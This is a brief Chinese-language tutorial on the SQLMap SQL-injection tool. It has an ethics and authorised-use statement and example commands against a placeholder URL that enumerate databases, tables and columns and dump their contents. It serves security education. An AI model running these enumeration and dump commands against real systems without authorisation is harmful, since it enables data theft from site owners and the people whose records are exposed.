# SQLMap 教學

## 資訊安全道德規範與使用聲明

本教材僅供資訊安全教育、合法授權測試及防禦研究使用。

- 僅於自行建置的實驗環境或取得明確授權的系統進行測試。
- 遵守授權範圍及相關法律規範。
- 不得擅自存取、擷取、修改或散布他人資料。
- 教學應使用虛構資料，避免涉及真實個人資料。
- 發現漏洞應循適當管道通報，並協助修補。

## SqlMap 基本掃描

1. 目標 URL：`http://example.com/vulnerable.php?id=1`
2. 基本掃描

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1"
```

## 常用指令

- `--dbs`：列出所有資料庫的名稱。
- `--tables -D <資料庫名稱>`：列出指定資料庫中的所有表格名稱。
- `--columns -T <表格名稱> -D <資料庫名稱>`：列出指定表格中的所有欄位名稱。
- `--dump -T <表格名稱> -D <資料庫名稱> -C <欄位名稱1,欄位名稱2>`：傾印（下載）指定表格或指定欄位的資料。
- `--current-db`：獲取當前使用者連接的資料庫名稱。
- `--current-user`：獲取當前資料庫使用者名稱。

## SqlMap 提高掃描精準度

1. 指定參數

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --data="id=1"
```

1. 指定資料庫

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --dbms=mysql
```

## SqlMap 列出資料

1. 列出資料庫

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --dbs
```

2. 列出資料表名：選擇 mydatabase 資料庫，列出其下的所有資料表

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" -D mydatabase --tables
```

3. 列出欄位名 選擇資料表 mytable，列出其下的所有欄位名：

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" -D mydatabase -T mytable --columns
```

4. 提取資料 選擇某個表，例如 mytable，提取其下的所有資料：

```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" -D mydatabase -T mytable --dump
```

## 補充：清除測試快取

`--flush-session`：清除 SQLmap 先前的測試工作階段快取，並非清除網站的 PHP Session。

> 編輯說明：重複投影片合併一次；道德規範與快取說明為新增內容。原投影片的「指定參數」實際是傳送 POST 資料，「指定資料庫」實際是指定 DBMS 類型。
